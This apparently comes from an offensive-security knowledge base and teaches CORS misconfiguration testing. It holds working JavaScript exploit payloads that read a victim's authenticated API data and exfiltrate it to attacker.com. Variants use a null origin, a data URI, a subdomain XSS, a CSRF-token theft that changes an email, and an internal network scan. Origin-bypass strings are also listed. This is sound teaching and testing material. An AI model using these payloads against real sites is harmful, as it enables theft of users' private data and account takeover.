# CORS Misconfiguration

> **OWASP Mapping:** WSTG-CLNT-09 — Testing for Cross-Origin Resource Sharing
> **OWASP Top 10:** A01:2021 — Broken Access Control
> **CWE:** CWE-346
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

Cross-Origin Resource Sharing (CORS) is a browser mechanism that allows controlled access to resources from a different origin. When misconfigured, CORS policies can allow an attacker's website to read sensitive data from the target application using the victim's authenticated session. Unlike CSRF, which forces actions, CORS misconfigurations enable data theft — the attacker can read API responses, user profile data, authentication tokens, and any other information the victim's session can access.

CORS vulnerabilities are particularly impactful because they are silent (no user interaction beyond visiting the attacker's page), affect all users with active sessions, and can expose data that is not available through any other cross-origin mechanism. The root cause is almost always developer misunderstanding of how CORS headers interact with browser security policies.

## Technical Deep-Dive

### CORS Fundamentals

#### Simple Requests

Requests using GET, HEAD, or POST with simple headers do not trigger a preflight. The browser sends the request and checks the response headers:

```http
GET /api/user/profile HTTP/1.1
Host: target.com
Origin: https://attacker.com
Cookie: session=abc123
```

Response:

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://attacker.com
Access-Control-Allow-Credentials: true

{"username": "victim", "email": "victim@example.com", "ssn": "123-45-6789"}
```

If `Access-Control-Allow-Origin` matches the requesting origin and `Access-Control-Allow-Credentials: true` is set, the attacker's JavaScript can read the response.

#### Preflight Requests

Non-simple requests (custom headers, PUT/DELETE methods, JSON content-type) trigger an OPTIONS preflight:

```http
OPTIONS /api/admin/users HTTP/1.1
Host: target.com
Origin: https://attacker.com
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: Content-Type, Authorization
```

The server must explicitly allow the method and headers for the actual request to proceed.

#### Credentialed Requests

For cookies to be included in cross-origin requests:

1. The request must include `credentials: 'include'` (fetch) or `withCredentials: true` (XHR)
2. The response must include `Access-Control-Allow-Credentials: true`
3. `Access-Control-Allow-Origin` must be a specific origin (NOT `*`)

### Origin Reflection Vulnerability

The most common and dangerous CORS misconfiguration — the server reflects whatever `Origin` header is sent:

```python
# Vulnerable server code
response.headers['Access-Control-Allow-Origin'] = request.headers.get('Origin')
response.headers['Access-Control-Allow-Credentials'] = 'true'
```

#### Detection

Send a request with an arbitrary Origin:

```http
GET /api/sensitive-data HTTP/1.1
Host: target.com
Origin: https://attacker.com
Cookie: session=abc123
```

If the response contains:

```http
Access-Control-Allow-Origin: https://attacker.com
Access-Control-Allow-Credentials: true
```

The application is vulnerable.

#### Exploitation

```html
<script>
fetch('https://target.com/api/user/profile', {
  credentials: 'include'
})
.then(response => response.json())
.then(data => {
  // Exfiltrate sensitive data
  fetch('https://attacker.com/collect', {
    method: 'POST',
    body: JSON.stringify(data),
    mode: 'no-cors'
  });
  document.getElementById('output').textContent = JSON.stringify(data);
});
</script>
```

### Null Origin Exploitation

Some applications whitelist the `null` origin:

```http
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

The `null` origin is sent by:

- **Sandboxed iframes**: `<iframe sandbox="allow-scripts">`
- **Data URIs**: `data:text/html,<script>...</script>`
- **File protocol**: `file:///path/to/page.html`
- **Cross-origin redirects**: In some browsers

#### Sandboxed iframe Exploit

```html
<iframe sandbox="allow-scripts allow-forms" srcdoc="
<script>
fetch('https://target.com/api/user/profile', {credentials: 'include'})
  .then(r => r.json())
  .then(d => {
    // Exfiltrate via top window or direct request
    parent.postMessage(JSON.stringify(d), '*');
  });
</script>
"></iframe>

<script>
window.addEventListener('message', function(e) {
  fetch('https://attacker.com/collect', {
    method: 'POST',
    body: e.data,
    mode: 'no-cors'
  });
});
</script>
```

#### Data URI Exploit

```html
<script>
var data_uri = "data:text/html,<script>" +
  "fetch('https://target.com/api/profile',{credentials:'include'})" +
  ".then(r=>r.text())" +
  ".then(d=>window.open('https://attacker.com/collect?data='+btoa(d)))" +
  "<\/script>";
var win = window.open(data_uri);
</script>
```

### Subdomain Trust Abuse

Applications may trust all subdomains:

```python
# Vulnerable: trusts *.example.com
origin = request.headers.get('Origin')
if origin and origin.endswith('.example.com'):
    response.headers['Access-Control-Allow-Origin'] = origin
    response.headers['Access-Control-Allow-Credentials'] = 'true'
```

If the attacker can find XSS on any subdomain (e.g., `forum.example.com`, `blog.example.com`), they can exploit the CORS trust:

```javascript
// XSS on forum.example.com reads data from api.example.com
fetch('https://api.example.com/api/sensitive-data', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://attacker.com/exfil', {method: 'POST', body: JSON.stringify(d), mode: 'no-cors'}));
```

Also consider: subdomain takeover of an abandoned subdomain that is in the CORS whitelist.

### Prefix/Suffix Matching Bypass

#### Suffix Matching

```python
# Vulnerable: checks if origin ends with "example.com"
if origin.endswith('example.com'):
    allow(origin)
```

Bypass: `https://attackerexample.com` (no dot before the domain)

#### Prefix Matching

```python
# Vulnerable: checks if origin starts with expected value
if origin.startswith('https://example.com'):
    allow(origin)
```

Bypass: `https://example.com.attacker.com`

#### Contains Check

```python
# Vulnerable: checks if expected domain appears anywhere
if 'example.com' in origin:
    allow(origin)
```

Bypass: `https://example.com.attacker.com` or `https://attacker.com/example.com`

#### Regex Without Anchoring

```python
# Vulnerable: regex not anchored
import re
if re.search(r'example\.com', origin):
    allow(origin)
```

Bypass: `https://example.com.attacker.com`

Secure pattern:

```python
# Correct: exact match or properly anchored subdomain match
ALLOWED_ORIGINS = {'https://example.com', 'https://app.example.com'}
if origin in ALLOWED_ORIGINS:
    allow(origin)
```

### CORS + CSRF Combination

CORS misconfigurations can enhance CSRF attacks:

1. Read a CSRF token from a protected page via CORS
2. Use the token to submit a forged request

```html
<script>
// Step 1: Read CSRF token via CORS misconfiguration
fetch('https://target.com/account/settings', {credentials: 'include'})
  .then(r => r.text())
  .then(html => {
    var match = html.match(/csrf_token" value="([^"]+)"/);
    var token = match[1];

    // Step 2: Submit forged request with stolen token
    fetch('https://target.com/account/change-email', {
      method: 'POST',
      credentials: 'include',
      headers: {'Content-Type': 'application/x-www-form-urlencoded'},
      body: 'email=attacker@evil.com&csrf_token=' + token
    });
  });
</script>
```

### Internal Network Access via CORS

If an internal application has permissive CORS and is accessible from the victim's browser:

```html
<script>
// Scan internal network via CORS
var internalIPs = ['192.168.1.1', '10.0.0.1', '172.16.0.1'];
internalIPs.forEach(function(ip) {
  fetch('http://' + ip + '/api/config', {credentials: 'include'})
    .then(r => r.json())
    .then(data => {
      fetch('https://attacker.com/internal-data', {
        method: 'POST',
        body: JSON.stringify({ip: ip, data: data}),
        mode: 'no-cors'
      });
    })
    .catch(() => {}); // Ignore failures
});
</script>
```

This is especially dangerous when internal admin panels have `Access-Control-Allow-Origin: *`.

### Testing Methodology

#### Step-by-Step Testing

```
1. Send a request with Origin: https://attacker.com
   → Check if ACAO reflects the origin with ACAC: true

2. Send with Origin: null
   → Check if ACAO: null is returned with ACAC: true

3. Send with Origin: https://target.com.attacker.com
   → Check for suffix/prefix matching bypass

4. Send with Origin: https://attackertarget.com
   → Check for loose string matching

5. Send with Origin: https://subdomain.target.com
   → Check if any subdomain is trusted

6. Check if ACAO: * is used with sensitive endpoints
   → While credentials won't be included, non-authenticated data may be exposed

7. Test preflight responses for method/header allowance
   → Check if dangerous methods (PUT, DELETE) are allowed cross-origin
```

#### Burp Suite Workflow

1. **Match and Replace**: Add a rule to automatically insert `Origin: https://attacker.com` header on all requests. Monitor responses for `Access-Control-Allow-Origin` reflection.
2. **Scanner**: Burp's active scanner includes CORS misconfiguration checks.
3. **Repeater**: Manually test different Origin values against sensitive endpoints.
4. **Intruder**: Test multiple origin variations against a single endpoint:
   - `https://attacker.com`
   - `null`
   - `https://target.com.attacker.com`
   - `https://attackertarget.com`
   - `https://subdomain.target.com`
5. **Search**: After scanning, search Proxy history for `Access-Control-Allow-Origin` responses.

### Identifying Sensitive Endpoints

Focus CORS testing on endpoints that return:

- User profile information
- Authentication tokens or session data
- Financial data or PII
- API keys or secrets
- Internal configuration
- Admin functionality

## Detection & Mitigation Awareness

| Misconfiguration | Risk | Fix |
|---|---|---|
| Origin reflection | Critical | Strict allowlist of origins |
| Null origin allowed | High | Do not whitelist null |
| Subdomain wildcard | Medium-High | Limit to specific subdomains |
| Prefix/suffix matching | High | Exact string matching |
| `ACAO: *` on sensitive data | Medium | Restrict to specific origins |
| Missing Vary: Origin | Low | Add `Vary: Origin` to prevent caching issues |

Detection challenges:

- CORS requests look like normal browser requests in server logs
- Origin header manipulation is invisible to network-level monitoring
- No clear indicator distinguishing legitimate cross-origin requests from malicious ones

## Cross-References

- [CSRF](csrf.md) — CORS misconfiguration enabling CSRF token theft
- [SSRF](../08-server-side-attacks/ssrf.md) — Internal network access parallels
- [OAuth/OIDC Attacks](../04-authentication-attacks/oauth-oidc-attacks.md) — CORS issues in OAuth token endpoints

## References

- OWASP Testing Guide: Testing for CORS (WSTG-CLNT-09)
- PortSwigger Web Security Academy: CORS
- CWE-346: Origin Validation Error
- MDN Web Docs: Cross-Origin Resource Sharing (CORS)
- "Exploiting CORS misconfigurations for Bitcoins and bounties" — James Kettle
